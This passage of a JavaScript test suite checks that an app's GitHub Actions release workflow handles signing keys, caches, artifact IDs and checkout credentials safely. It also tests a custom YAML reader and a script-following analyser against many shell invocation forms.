		assert.ok(output, `${build} does not hand on its upload's artifact-id as an output`);
		const [draft] = [...release].filter(([, j]) => /gh release create/.test(j.code)).map(([name]) => name);
		const downloads = steps(release.get(draft)).filter(step => /uses:\s*actions\/download-artifact@/.test(step));
		assert.equal(downloads.length, 1);
		assert.match(downloads[0], new RegExp(`^\\s+artifact-ids:\\s*\\$\\{\\{\\s*needs\\.${build}\\.outputs\\.${output}\\s*\\}\\}\\s*$`, 'm'));
		assert.doesNotMatch(downloads[0], /^\s+(name|pattern|merge-multiple|run-id|repository|github-token|digest-mismatch):/m, 'the download is chosen or checked by something besides the ID');
		assert.ok(release.get(draft).needs.includes(build));
	});

	test('release.yml: no cache reaches a job that holds the keys', () => {
		for (const name of holdsKeys) {
			const found = steps(release.get(name));
			assert.ok(found.length > 0, name);
			for (const step of found) {
				assert.doesNotMatch(step, /uses:\s*actions\/cache(\/\w+)?@/, `${name}: ${step.trim()}`);
				if (!/uses:\s*actions\/setup-(node|python|go|java|dotnet)@/.test(step)) continue;
				assert.doesNotMatch(step, /^\s+cache(-dependency-path)?:/m, `${name}: ${step.trim()}`);
				if (/setup-node@/.test(step)) assert.match(step, /^\s+package-manager-cache:\s*false\s*$/m, `${name}: setup-node may turn its cache on by itself`);
			}
		}
	});

	test('release.yml: the keys are gone before the packaged app and its engine start, and not before the last step that needs them', () => {
		for (const name of holdsKeys) {
			const found = steps(release.get(name));
			const at = pattern => found.findIndex(step => pattern.test(step));
			const removal = at(/security delete-keychain "\$RUNNER_TEMP\/signing\.keychain-db"/);
			assert.ok(removal >= 0, `${name} never removes the signing keychain`);
			assert.match(found[removal], /rm -f "\$RUNNER_TEMP\/notary\.p8"/);
			assert.match(found[removal], /^\s+if:\s*always\(\)\s*$/m, 'the keys must go whatever failed before');
			// And the step fails if either is still there, rather than swallow a delete that did not happen.
			for (const file of ['signing\\.keychain-db', 'notary\\.p8']) {
				assert.match(found[removal], new RegExp(`\\[\\s+-e\\s+"\\$RUNNER_TEMP/${file}"\\s+\\]`), `the removal does not check that ${file.replace('\\', '')} is gone`);
			}
			assert.match(found[removal], /\bexit 1\b/);
			assert.doesNotMatch(found[removal], /^\s+continue-on-error:/m);
			for (const needs of [/\.\/build\.sh release/, /\.\/release\.sh/, /spctl --assess/, /stapler validate/]) {
				const step = at(needs);
				assert.ok(step >= 0 && step < removal, `${needs} runs after the keys are gone`);
			}
			for (const later of [/check-release-build\.mts[^\n]*--open-app/, /uses:\s*actions\/upload-artifact@/]) {
				const step = at(later);
				assert.ok(step > removal, `${later} runs while the keys are there`);
			}
			// Nothing after the removal is handed a key again.
			for (const step of found.slice(removal + 1)) {
				assert.doesNotMatch(step, /secrets|notary\.p8|keychain-db|SIGN_IDENTITY|SPARKLE_PRIVATE_KEY/, step.trim());
			}
		}
	});

	test('release.yml: the draft refuses an empty or malformed artifact ID before it downloads anything', () => {
		// download-artifact with an empty artifact-ids downloads every artifact of the run.
		const [draft] = [...release].filter(([, j]) => /gh release create/.test(j.code)).map(([name]) => name);
		const found = steps(release.get(draft));
		const download = found.findIndex(step => /uses:\s*actions\/download-artifact@/.test(step));
		const output = /^\s+artifact-ids:\s*(\$\{\{\s*needs\.[\w-]+\.outputs\.[\w-]+\s*\}\})\s*$/m.exec(found[download] ?? '')?.[1];
		assert.ok(output, 'the download names no artifact ID from a job output');
		const escape = s => s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
		const guards = found.slice(0, download).filter(step => {
			const variable = new RegExp(`^\\s+([A-Z_][A-Z0-9_]*):\\s*${escape(output)}\\s*$`, 'm').exec(step)?.[1];
			if (!variable) return false;
			const script = /^\s+run:\s*\|\n([\s\S]*)$/m.exec(step)?.[1] ?? '';
			return !/\$\{\{/.test(script)
				&& new RegExp(`\\[\\[\\s*!\\s*"?\\$\\{?${variable}\\}?"?\\s*=~\\s*\\^\\[0-9\\]\\+\\$\\s*\\]\\]`).test(script)
				&& /\bexit 1\b/.test(script)
				&& !/^\s+(if|continue-on-error):/m.test(step);
		});
		assert.equal(guards.length, 1, 'no step before the download reads the ID from env and stops on anything but digits');
	});

	test('release.yml: no checkout leaves the token in .git/config', () => {
		for (const [name, j] of release) {
			for (const step of j.text.split(/\n(?= {6}- )/)) {
				if (/uses:\s*actions\/checkout@/.test(step)) assert.match(step, /^\s+persist-credentials:\s*false\b/m, `${name}: ${step.trim()}`);
			}
		}
	});

	test('release.yml: no install script runs in a job that holds the keys', () => {
		for (const name of holdsKeys) assert.deepEqual(withScripts(release.get(name).code), [], name);
		// And every script of the repository that job runs, and every one those run, found by following them.
		const ran = scriptsRun(holdsKeys.map(name => release.get(name).code).join('\n'));
		for (const script of ['app/build.sh', 'app/release.sh', 'app/remote-helper.sh', 'app/check-release-build.mts', 'app/release-notes.mjs']) {
			assert.ok(ran.has(script), `${script} runs where the keys are, but following the scripts did not find it`);
		}
		for (const script of ran) assert.deepEqual(withScripts(codeOf(readOrThrow(script), script)), [], script);
	});

	/** A script's text without its whole-line comments, which run nothing. #1136: by the file's kind, so that a shell
	 * line starting `//` (`//usr/bin/env npm install`) is read as the command it is; this drops only lines main's rule
	 * dropped, so the floor is only made stricter (commentLines). */
	const codeOf = (text, path) => {
		const comments = commentLines(text, SLASH_COMMENTS.test(path));
		return text.split('\n').filter((_, i) => !comments[i]).join('\n');
	};

	/** Every script of the repository that `code` runs (`./x.sh`, `node x.mjs`, `swift x.swift`, `bash x`), and every one
	 * those run in turn, as paths from the top of the checkout. A name is looked for from the top and from app/, where the
	 * release job's steps and build.sh run. */
	function scriptsRun(code) {
		const found = new Set();
		const queue = [[code, 'the jobs']];
		while (queue.length) {
			const text = codeOf(...queue.shift());
			for (const [, name] of text.matchAll(/(?:^|[\s;&|("'])(?:\.\/|(?:node|swift|bash|zsh|sh)\s+"?)([\w./-]+\.(?:sh|mjs|mts|js|ts|swift))\b/gm)) {
				for (const path of [name.replace(/^\.\//, ''), `app/${name.replace(/^\.\//, '')}`]) {
					if (found.has(path)) break;
					let text;
					try {
						text = readOrThrow(path);
					} catch {
						continue;
					}
					found.add(path);
					queue.push([text, path]);
					break;
				}
			}
		}
		return found;
	}

	test('release.yml: the same checks as before, and every one of them before the keys are used', () => {
		const all = [...release.values()].map(j => j.code).join('\n');
		const where = pattern => [...release].filter(([, j]) => pattern.test(j.code)).map(([name]) => name);
		const checks = {
			tag: /app\/VERSION[\s\S]*merge-base --is-ancestor "\$GITHUB_SHA" origin\/main[\s\S]*CHANGELOG\.md/,
			install: /^\s+npm ci\s*$/m,
			types: /^\s+npm run check\s*$/m,
			tests: /^\s+npm test\s*$/m,
		};
		const build = where(/\.\/build\.sh release/);
		assert.equal(build.length, 1, 'one job builds the app');
		for (const [check, pattern] of Object.entries(checks)) {
			const jobsWithIt = where(pattern);
			assert.equal(jobsWithIt.length, 1, `${check}: in ${jobsWithIt.join(', ') || 'no job'}`);
			assert.ok(before(release, build[0]).has(jobsWithIt[0]), `${check} runs in ${jobsWithIt[0]}, which ${build[0]} does not wait for`);
			assert.ok(!holdsKeys.includes(jobsWithIt[0]), `${check} runs beside the keys`);
		}
		for (const pattern of [
			/\.\/release\.sh/, /spctl --assess --type execute/, /spctl --assess --type open/, /stapler validate "build\/pi²\.app"/,
			/stapler validate build\/release\/pi2-\*\.dmg/, /check-release-build\.mts "app\/build\/release\/pi2-\$version\.zip"[^\n]*--open-app/,
			/check-release-build\.mts "app\/build\/release\/pi2-\$version\.dmg"/,
		]) assert.match(all, pattern);
		assert.match(all, /gh release create "\$GITHUB_REF_NAME" --draft --verify-tag[\s\S]*pi2-\*\.dmg pi2-\*\.zip appcast\.xml/);
	});
	/** main's checks, each as [name, check], run on release.yml's text and the scripts `readScript` reads. */
	return ({ text, readScript: reader }) => {
		releaseText = text;
		readScript = reader;
		release = jobs(text);
		holdsKeys = [...release].filter(([, j]) => j.secrets || j.environment).map(([name]) => name);
		return checks;
	};
})();

// ---------------------------------------------------------------------------------------------------------------------
// The checks of the reader itself.

test('a job\'s permissions are read in every form, and a form not understood counts as write', () => {
	const read = lines => readPermissions(['    permissions:' + lines[0], ...lines.slice(1), '    steps: []']);
	assert.deepEqual(read([' write-all']), { '*': 'write' });
	assert.deepEqual(read([' read-all']), { '*': 'read' });
	assert.deepEqual(read([' "write-all" # all']), { '*': 'write' });
	assert.deepEqual(read([' { contents: write }']), { contents: 'write' });
	assert.deepEqual(read([' {contents: read, "actions": \'write\'}']), { contents: 'read', actions: 'write' });
	assert.deepEqual(read([' {}']), {});
	assert.deepEqual(read([' {} # none']), {});
	assert.deepEqual(read(['', '      contents: "write"']), { contents: 'write' });
	assert.deepEqual(read(['', '      "actions": write']), { actions: 'write' });
	assert.deepEqual(read(['', "      'id-token': 'write' # why"]), { 'id-token': 'write' });
	assert.deepEqual(read(['', '        contents: write', '        actions: read']), { contents: 'write', actions: 'read' });
	assert.deepEqual(read([' ${{ fromJSON(x) }}']), { 'unreadable: ${{ fromJSON(x) }}': 'write' });
	assert.deepEqual(read(['', '      contents: *perm']), { 'unreadable: contents: *perm': 'write' });
	assert.deepEqual(read([' { contents: read, nested: { a: b } }']), { contents: 'read', 'unreadable: nested: { a: b }': 'write' });
	assert.equal(readPermissions(['    steps: []']), null);
	assert.deepEqual(readPermissions(['    "permissions":', '      contents: write']), { contents: 'write' });
	// The forms GitHub refuses, each read as write rather than as nothing (#1118).
	const write = permissions => assert.ok(permissions && Object.values(permissions).includes('write'), JSON.stringify(permissions));
	write(readPermissions(['    ? permissions', '    : write-all', '    steps: []']));
	write(readPermissions(['    permissions:', '      contents: read', '    permissions: write-all']));
	write(readPermissions(['    permissions: {}', '    permissions:', '      contents: read']));
	write(readPermissions(['    permissions:', '\tcontents: write', '    steps: []']));
	write(readPermissions(['    permissions:', '      contents: read', '    \tactions: write']));
	write(readPermissions(['\tpermissions: write-all', '    steps: []']));
	// A bare `permissions:`, with nothing under it (#1160).
	write(readPermissions(['    permissions:', '    steps: []']));
	write(readPermissions(['    permissions: # none', '', '    steps: []']));
	// A tab inside a script is the script's.
	assert.deepEqual(readPermissions(['    permissions:', '      contents: read', '    steps:', '      - run: |', '          cat <<-EOF', '          \t\tx', '          \tEOF']), { contents: 'read' });
});

test('no workflow uses a YAML anchor or alias: none is used, and an alias would carry a secret or a permission into another job unseen', () => {
	for (const [anchored, expected] of [
		['        env: &notary', true], ['      - env: *notary', true], ['    permissions: *perms', true], ['      - *step', true],
		['      <<: *defaults', true], ['    needs: [*a]', true], ['    x: {a: *b}', true],
		['        run: a && b', false], ['        run: ls pi2-*.dmg', false], ["      - cron: '0 * * * *'", false],
		['    tags: ["v*"]', false], ['        run: echo "*x &y"', false], ['  # &a *b', false], ['        run: |\n          *) echo &x\n          *y', false],
	]) assert.equal(anchors(anchored).length > 0, expected, anchored);
	for (const name of workflows) assert.deepEqual(anchors(read(name)), [], `${name} uses YAML anchors or aliases, which this test refuses`);
});

test('a job\'s permissions are read whole, comments between them included', () => {
	const found = jobs(['jobs:', '  sign:', '    permissions:', '      # why', '      contents: read', '', '      # and why', '      actions: write', '    steps:', '      - run: true', ''].join('\n'));
	assert.deepEqual(found.get('sign').permissions, { contents: 'read', actions: 'write' });
	assert.deepEqual(jobs('jobs:\n  a:\n    permissions: {}\n    steps: []\n').get('a').permissions, {});
	assert.equal(jobs('jobs:\n  a:\n    steps: []\n').get('a').permissions, null);
});

test('a job runs to the next job\'s key, whatever the indentation of the comments and blank lines between (#1118)', () => {
	const found = jobs([
		'jobs:', '  a:', '# a note at column 0', '    runs-on: x', ' # one space in', '', '   ', '    environment: release',
		'#', '    steps:', '# between steps', '      - run: true', '#', '        env:', '          X: ${{ secrets.A }}',
		'  # before b', '  b:', '#', '    needs: a', '    permissions:', '# inside the block', '      contents: write', '',
	].join('\n'));
	assert.deepEqual([...found.keys()], ['a', 'b']);
	assert.equal(found.get('a').environment, 'release');
	assert.equal(found.get('a').secrets, true);
	assert.equal(steps(found.get('a')).length, 1);
	assert.deepEqual(found.get('b').needs, ['a']);
	assert.deepEqual(found.get('b').permissions, { contents: 'write' });
	// A top-level key after the jobs ends the last one.
	const ended = jobs('jobs:\n  a:\n    steps: []\n# note\npermissions: {}\n');
	assert.doesNotMatch(ended.get('a').code, /permissions/);
});

test('a workflow whose shape the reader cannot follow is refused, naming the line', () => {
	const base = ['on: push', 'jobs:', '  a:', '    runs-on: x', '    steps:', '      - run: true'];
	const shapes = [
		['a tab', [...base, '\t    environment: release'], 7],
		['a tab after spaces', [...base.slice(0, 4), '  \t  environment: release', ...base.slice(4)], 5],
		['a second document', [...base, '---', 'jobs:'], 7],
		['a directive', ['%YAML 1.2', ...base], 1],
		['jobs given twice', [...base, 'jobs:', '  b:', '    environment: release'], 7],
		['a job given twice', [...base, '  a:', '    environment: release'], 7],
		['a job at three spaces', [...base, '   b:', '    environment: release'], 7],
		['a job on one line', [...base, '  b: { environment: release }'], 7],
		['a quoted job', [...base, '  "b":', '    environment: release'], 7],
		['a job\'s key quoted', [...base, '    "environment": release'], 7],
		['a job\'s key explicit', [...base, '    ? environment', '    : release'], 7],
		['a job\'s key given twice', [...base, '    runs-on: y'], 7],
		['a key no job has', [...base, '    environmnt: release'], 7],
		['a job\'s keys deeper', [...base, '  b:', '      environment: release'], 8],
		['a line between the levels', [...base, '   environment: release'], 7],
		['a step not six spaces in', [...base.slice(0, 5), '        - run: true'], 6],
		['a list item as a job\'s key', [...base, '    - environment: release'], 7],
		['an alias', [...base, '    env: *x'], 7],
		['jobs on one line', ['on: push', 'jobs: {}'], 2],
		// #1118, the second read: a comment starts no block, and every line is one of the shapes the reader knows.
		['a key after a comment ending in ": |"', [...base.slice(0, 4), '# note: |', '    "environment": release'], 6],
		['a space before a job\'s colon', [...base, '    environment : release'], 7],
		['a space before a top-level colon', ['on : push', ...base.slice(1)], 1],
		['a quoted top-level key', [...base, '"env":', '  A: b'], 7],
		['a flow mapping', [...base, '    env: {A: b}'], 7],
		['a nested flow sequence', [...base, '    needs: [[a]]'], 7],
		['a flow sequence holding a mapping', [...base, '    needs: [a: b]'], 7],
		['a quoted value over two lines', [...base, '    name: "a', '      b"'], 7],
		['a tag', [...base, '    env: !!map', '      A: b'], 7],
		['a step as a flow mapping', [...base.slice(0, 5), '      - {run: true}'], 6],
		['a step with more spaces after its dash', [...base.slice(0, 5), '      -   run: true'], 6],
		['a step\'s key quoted', [...base, '        "shell": python'], 7],
		['a step\'s key with a space before its colon', [...base, '        shell : python'], 7],
		['a key no step has', [...base, '        environment: release'], 7],
		['a step\'s key given twice', [...base, '        run: false'], 7],
		['a step\'s key at seven spaces', [...base, '       env: {}'], 7],
		['a step\'s key after its block, with a space before its colon', [...base.slice(0, 5), '      - run: |', '          true', '        shell : python'], 8],
		['a CR', ['on: push', 'jobs:', '  a:', '    runs-on: x\r    environment: release', '    steps:', '      - run: true'], 4],
		['U+2028', ['on: push', 'jobs:', '  a:', '    runs-on: x\u2028    environment: release', '    steps:', '      - run: true'], 4],
		['U+0085', ['on: push', 'jobs:', '  a:', '    runs-on: x\u0085    environment: release', '    steps:', '      - run: true'], 4],
		['a reusable workflow', [...base, '  b:', '    uses: ./.github/workflows/x.yml'], 8],
		// #1136: ordinary YAML the reader refuses, each with the shape to write instead.
		['with: as a flow mapping', [...base, '        with: { node-version: 26 }'], 7, /a flow mapping .*; write it as a block, one `key: value` per line/],
		['concurrency as a flow mapping', ['on: push', 'concurrency: { group: x }', ...base.slice(1)], 2, /a flow mapping .*; write it as a block/],
		['a matrix item as a flow mapping', [...base.slice(0, 4), '    strategy:', '      matrix:', '        include:', '          - { os: macos-26 }', ...base.slice(4)], 8, /a list item written as a flow mapping \(- \{ … \}\), which this reader does not follow; write it as `- key: value`/],
		['a run: block with an indentation indicator', [...base.slice(0, 5), '      - run: |2', '            true'], 6, /an indentation indicator \(\|2\)/],
		['an if: carried onto a second line', [...base.slice(0, 4), "    if: github.ref == 'refs/heads/main' &&", '      github.actor == github.repository_owner', ...base.slice(4)], 6, /a value carried on from the line above; .*as a block: `key: >-`/],
	];
	for (const [what, lines, line, why] of shapes) {
		assert.throws(() => jobs(lines.join('\n')), new RegExp(`line ${line}:`), what);
		if (why) assert.match(readJobs(lines.join('\n')).faults.find(fault => fault.startsWith(`line ${line}:`)), why, what);
	}
	// And what to write instead is read (#1136).
	assert.doesNotThrow(() => jobs([...base.slice(0, 4), '    if: >-', "      github.ref == 'refs/heads/main' &&", '      github.actor == github.repository_owner', '    strategy:', '      matrix:', '        include:', '          - os: macos-26', '            xcode: x', ...base.slice(4), '        with:', '          node-version: 26'].join('\n')));
	assert.throws(() => jobs('on: push\n'), /no jobs/);
	// Each refusal ends with the shape to write instead (#1136).
	for (const [, lines] of shapes) {
		for (const fault of readJobs(lines.join('\n')).faults) assert.match(fault, /; (?:write|give|use|put|indent|save|add|quote|close) [^;]+$/, fault);
	}
	// What is not structure: a comment, however it ends, and a `#` inside a quoted value or not after a space.
	const commented = jobs([
		...base.slice(0, 4), '# note: |', '    name: "a # b: |"', '    environment: release # why: |', '    timeout-minutes: 5#x', ...base.slice(4),
		'        env:', '          A: \'it\'\'s # here\'',
	].join('\n'));
	assert.equal(commented.get('a').environment, 'release');
	// A block holds only what is deeper than its key: the step's keys after it are read.
	const block = jobs([...base.slice(0, 5), '      - run: |', '          echo "environment: release"', '        env:', '          A: b', ''].join('\n'));
	assert.match(steps(block.get('a'))[0], /env:\n {10}A: b/);
	assert.doesNotThrow(() => jobs([...base.slice(0, 5), '      - run: |', '          cat <<-EOF', '          \t\tx', '          \tEOF'].join('\n')));
	for (const name of workflows) assert.doesNotThrow(() => jobs(read(name)), name);
});

test('every way a script is run is followed (#1118)', () => {
	const files = {
		'app/extra.sh': '#!/bin/bash\ntrue\n', 'app/extra.mjs': 'import "./more.mjs";\n', 'app/more.mjs': '', 'engine/scripts/x.ts': 'import { y } from "./y.ts";\n',
		'engine/scripts/y.ts': '', 'app/run-me': '#!/bin/bash\n./extra.sh\n', 'app/sub/inner.sh': '#!/bin/bash\ntrue\n', 'app/extra.py': '',
	};
	const found = code => {
		const followed = follow([{ file: 'x', code, cwd: 'app', line: 1 }], path => files[path] ?? null);
		assert.deepEqual(followed.faults, [], code);
		return [...followed.scripts.keys()].sort();
	};
	for (const code of [
		'./extra.sh', 'bash extra.sh', 'bash -e extra.sh', 'bash -eo pipefail extra.sh', 'bash --noprofile --norc -e extra.sh', 'bash -- extra.sh',
		'zsh extra.sh', 'sh -c ./extra.sh', "sh -c './extra.sh'", 'zsh -c "bash extra.sh"', 'bash -ec \'cd . && ./extra.sh\'',
		'. extra.sh', '. ./extra.sh', 'source extra.sh', 'exec ./extra.sh', 'exec bash extra.sh', 'env A=1 B=2 ./extra.sh',
		'env -i bash extra.sh', '/usr/bin/env bash extra.sh', 'env -S "bash extra.sh"', 'nice ./extra.sh', 'nice -n 5 bash extra.sh', 'nohup ./extra.sh &',
		'echo x | xargs bash extra.sh', 'xargs -n 1 ./extra.sh < list', 'xargs -I {} sh -c "./extra.sh {}"', 'command ./extra.sh', 'time ./extra.sh',
		'timeout 10 ./extra.sh', 'sudo -u x ./extra.sh', 'X=./extra.sh; "$X"', 'X=extra.sh; bash "$X"', 'D=.; "${D}/extra.sh"',
		'if true; then ./extra.sh; fi', 'true && ./extra.sh || false', '(cd . && ./extra.sh)', 'x=$(./extra.sh)', 'x="$(echo "$(./extra.sh)")"',
		"trap './extra.sh' EXIT", "trap -- './extra.sh' EXIT", 'cat <<EOF\n$(./extra.sh)\nEOF', './extra.sh 2>&1 | tee log', 'LC_ALL=C ./extra.sh',
		'case $x in\n  a) ./extra.sh ;;\n  *) true ;;\nesac', 'f() { ./extra.sh; }', 'for f in a b; do ./extra.sh "$f"; done',
		'while read -r x; do ./extra.sh; done < list', 'diff <(./extra.sh) x', '{ ./extra.sh; } >&2', 'ls \\\n  && ./extra.sh',
	]) assert.deepEqual(found(code), ['app/extra.sh'], code);
	assert.deepEqual(found('./sub/inner.sh'), ['app/sub/inner.sh']);
	// `$'` and `$"` inside double quotes are two plain characters, so the script between is run (#1196's read): a reader
	// that took `$'` for a quote there would take it all for one word.
	assert.deepEqual(found('echo "$\'"; ./extra.sh; echo "\'"'), ['app/extra.sh']);
	assert.deepEqual(found('echo "a$"; ./extra.sh; echo "b$"'), ['app/extra.sh']);
	assert.deepEqual(found('time -p ./extra.sh'), ['app/extra.sh']);
	// A name given once, plainly, at the top of the script, then read (#1186): after a compound command closed, in a
	// function defined after it, with a comment that names it.
	for (const code of ['if a; then b; fi\nX=./extra.sh\n"$X"', 'X=./extra.sh # X is the script\nf() { "$X"; }\nf', 'X=./extra.sh\n# X=./other.sh\n"${X}"']) {
		assert.deepEqual(found(code), ['app/extra.sh'], code);
	}
	// A script's own folder, from `$0`: in zsh `${0:A:h}`, in any shell `$(dirname "$0")` and `${0%/*}`.
	for (const [script, line, shebang] of [
		['app/sub/zsh.sh', 'node "${0:A:h}/../extra.mjs"', '#!/bin/zsh'],
		['app/sub/dir.sh', 'node "$(dirname "$0")/../extra.mjs"', '#!/bin/bash'],
		['app/sub/cut.sh', 'D=${0%/*}; node "$D/../extra.mjs"', '#!/bin/bash'],
	]) {
		files[script] = `${shebang}\n${line}\n`;
		assert.deepEqual(found(`./sub/${script.split('/').pop()}`), ['app/extra.mjs', 'app/more.mjs', script].sort(), line);
	}
	files['app/sub/run-by-bash.sh'] = 'node "${0:A:h}/../extra.mjs"\n';
	assert.deepEqual(found('zsh sub/run-by-bash.sh'), ['app/extra.mjs', 'app/more.mjs', 'app/sub/run-by-bash.sh']);
	// Not where `$0` names no script, or the shell does not read the form: a sourced script keeps its caller's `$0`, which
	// at a step's level is a file of the runner's; bash leaves `${0:A:h}` unread.
	for (const [code, line] of [['. sub/dir.sh', 'app/sub/dir.sh:2'], ['bash sub/run-by-bash.sh', 'app/sub/run-by-bash.sh:1'], ['node "$(dirname "$0")/extra.mjs"', 'x:1']]) {
		const faults = follow([{ file: 'x', code, cwd: 'app', line: 1 }], path => files[path] ?? null).faults;
		assert.equal(faults.length, 1, `${code}: ${faults.join('; ')}`);
		assert.match(faults[0], new RegExp(`^${line}: .*cannot resolve`), code);
	}
	// After a cd the shell is elsewhere, and a relative `$0` names another file (#1136). Only `${0:A:h}`, absolute once
	// expanded, may be taken into a variable before the cd and used after it.
	for (const [script, lines, shebang] of [
		['app/sub/kept.sh', ['D="${0:A:h}"', 'cd /tmp', 'node "$D/../extra.mjs"'], '#!/bin/zsh'],
		['app/sub/own.sh', ['node "$(dirname "$0")/../extra.mjs"', 'cd "$(dirname "$0")"'], '#!/bin/bash'],
		['app/sub/sub.sh', ['X="$(cd "$(dirname "$0")" && pwd)"', 'node "$(dirname "$0")/../extra.mjs"'], '#!/bin/bash'],
		['app/sub/traps.sh', ['W="$(mktemp -d)"', 'trap \'rm -rf "$W"\' EXIT', "trap 'exit 129' HUP", "trap 'exit 130' INT", "trap 'exit 143' TERM", 'node "${0:A:h}/../extra.mjs"'], '#!/bin/zsh'],
	]) {
		files[script] = `${shebang}\n${lines.join('\n')}\n`;
		assert.deepEqual(found(`./sub/${script.split('/').pop()}`).filter(path => path !== script), ['app/extra.mjs', 'app/more.mjs'], lines.join('; '));
	}
	for (const [lines, shebang] of [
		[['cd ..', 'node "$(dirname "$0")/extra.mjs"'], '#!/bin/bash'],
		[['cd ..', 'node "${0%/*}/extra.mjs"'], '#!/bin/bash'],
		[['pushd /tmp', 'node "${0:A:h}/extra.mjs"'], '#!/bin/zsh'],
		[['D="$(dirname "$0")"', 'cd /tmp', 'node "$D/extra.mjs"'], '#!/bin/bash'],
		[['cd /tmp', 'D="${0:A:h}"', 'node "$D/extra.mjs"'], '#!/bin/zsh'],
		[['cd "$(dirname "$0")"', 'cd "$(dirname "$0")"'], '#!/bin/bash'],
		[['run() { node "$(dirname "$0")/extra.mjs"; }', 'cd /tmp', 'run'], '#!/bin/bash'],
		[['function run {', '  node "${0:A:h}/extra.mjs"', '}', 'cd /tmp', 'run'], '#!/bin/zsh'],
		[['D="$(dirname "$0")"', 'trap \'node "$D/extra.mjs"\' EXIT', 'cd /tmp'], '#!/bin/bash'],
		[['cd /tmp', '. "${0:A:h}/sourced.sh"'], '#!/bin/zsh'],
		// The second read of #1136: a cd however the shell is given it, and a script read in, which can run one.
		[['"cd" /tmp', 'node "$(dirname "$0")/extra.mjs"'], '#!/bin/bash'], [["'cd' /tmp", 'node "${0:A:h}/extra.mjs"'], '#!/bin/zsh'],
		[['\\cd /tmp', 'node "${0%/*}/extra.mjs"'], '#!/bin/bash'], [['command cd /tmp', 'node "${0%/*}/extra.mjs"'], '#!/bin/bash'],
		[['GO=cd', '"$GO" /tmp', 'node "${0%/*}/extra.mjs"'], '#!/bin/bash'], [['. ./lib.sh', 'node "$(dirname "$0")/extra.mjs"'], '#!/bin/bash'],
		[['source lib.sh', 'node "${0:A:h}/extra.mjs"'], '#!/bin/zsh'], [['builtin . ./lib.sh', 'node "${0%/*}/extra.mjs"'], '#!/bin/bash'],
		[["trap 'cd /tmp' DEBUG", 'node "${0%/*}/extra.mjs"'], '#!/bin/bash'], [['trap "c""d /tmp" DEBUG', 'node "${0%/*}/extra.mjs"'], '#!/bin/bash'],
		[["trap -- '. ./lib.sh' DEBUG", 'node "${0:A:h}/extra.mjs"'], '#!/bin/zsh'],
		// #1160: the trap's code read as the shell reads it, so a cd however it is spelt there.
		[["trap 'c\\d /tmp' DEBUG", 'node "${0:A:h}/extra.mjs"'], '#!/bin/zsh'], [["trap 'X=1 \\pushd /tmp' DEBUG", 'node "${0%/*}/extra.mjs"'], '#!/bin/bash'],
		[["trap 'trap \"c\\\\d /tmp\" DEBUG' EXIT", 'node "${0%/*}/extra.mjs"'], '#!/bin/bash'],
	]) {
		files['app/lib.sh'] = 'true\n';
		files['app/moved.sh'] = `${shebang}\n${lines.join('\n')}\n`;
		const faults = follow([{ file: 'x', code: './moved.sh', cwd: 'app', line: 1 }], path => files[path] ?? null).faults;
		assert.equal(faults.length, 1, `${lines.join('; ')}: ${faults.join('; ')}`);
		assert.match(faults[0], /^app\/moved\.sh:\d+: .*the script's own folder from \$0 after a cd/, lines.join('; '));
	}
	// Inside single quotes the shell keeps a form as typed: the path is that text, never the script's folder (#1136).
	for (const [line, shebang] of [["node '${0:A:h}/extra.mjs'", '#!/bin/zsh'], ['node \'$(dirname "$0")/extra.mjs\'', '#!/bin/bash'], ["node '${0%/*}'/extra.mjs", '#!/bin/bash']]) {
		files['app/quoted.sh'] = `${shebang}\n${line}\n`;
		const faults = follow([{ file: 'x', code: './quoted.sh', cwd: 'app', line: 1 }], path => files[path] ?? null).faults;
		assert.equal(faults.length, 1, `${line}: ${faults.join('; ')}`);
		assert.match(faults[0], /^app\/quoted\.sh:2: .*which is no file of the checkout/, line);
	}
	// A script sourced after a cd keeps its caller's `$0`, which no longer names the caller's file from there.
	files['app/sourced.sh'] = 'node "$(dirname "$0")/extra.mjs"\n';
	files['app/moved.sh'] = '#!/bin/bash\ncd /tmp\n. ./sourced.sh\n';
	assert.match(follow([{ file: 'x', code: 'bash moved.sh', cwd: 'app', line: 1 }], path => files[path] ?? null).faults.join('\n'), /^app\/sourced\.sh:1: .*after a cd/);
	assert.deepEqual(found('./run-me'), ['app/extra.sh', 'app/run-me']);
	assert.deepEqual(found('python3 extra.py'), ['app/extra.py']);
	for (const code of [
		'node extra.mjs', 'node --input-type=module extra.mjs', 'node --no-warnings extra.mjs a b', 'NODE="$(command -v node)"; "$NODE" extra.mjs',
		'nice node extra.mjs', 'node --import ./extra.mjs -e 1', 'node --test extra.mjs', 'node -e "import(\'./extra.mjs\')"',
		'node --input-type=module -e \'await import("./extra.mjs")\'',
	]) assert.deepEqual(found(code), ['app/extra.mjs', 'app/more.mjs'], code);
	assert.deepEqual(found('NODE="$(command -v node)"\n"$NODE" ../engine/scripts/x.ts "$ENGINE" >/dev/null'), ['engine/scripts/x.ts', 'engine/scripts/y.ts']);
	// What runs no script of the repository.
	for (const code of [
		'echo ./extra.sh', 'echo "bash extra.sh"', '# ./extra.sh', "cat > f <<'EOF'\n./extra.sh\nEOF", 'cat > f <<EOF\n./extra.sh\nEOF',
		'[[ -x ./extra.sh ]] && true', 'cp ./extra.sh x', 'command -v node', '/usr/bin/true', '/usr/libexec/PlistBuddy -c "Print :X" f',
		'swift build -c release', 'npm ci --ignore-scripts', 'A=("$APP"); B=(-x -y)', '(( n > 1 )) && true', 'x=$((1 + 2))',
		'for f in "$@"; do echo "$f"; done', 'case "$MODE" in dev) X=1 ;; *) exit 1 ;; esac', '[ -z "$X" ] || exit 1', 'node -e "1"',
		'exec >log 2>&1', 'text="${text//\\$\\(A\\)/$team.}"', 'echo "${1:+ $*}" ${#X} $# "${X:-$(date)}"', 'B="${0:A:h}/x"',
		'/usr/libexec/PlistBuddy -c "Print" f', '/System/Library/Frameworks/CoreServices.framework/Support/lsregister -u x', '//usr/bin/true',
	]) assert.deepEqual(found(code), [], code);
});

test('a way of running a script this check cannot follow fails, naming the line (#1118)', () => {
	const faults = code => follow([{ file: 'app/x.sh', code: `true\n${code}`, cwd: 'app', line: 1 }], path => (path === 'app/extra.sh' ? '#!/bin/bash\ntrue' : null)).faults;
	for (const [code, why] of [
		['bash "$EXTRA"', /cannot resolve/], ['. "$HOME/x.sh"', /cannot resolve/], ['X=true; X=./extra.sh; $X', /cannot resolve/], ['X=false; X=true; "$X"x', /cannot resolve/],
		// #1160, the second read: a name set by anything but a plain assignment has a value this check cannot resolve.
		['X=./extra.sh; for X in a; do :; done; $X', /cannot resolve/], ['X=./extra.sh; read -r X <f; $X', /cannot resolve/],
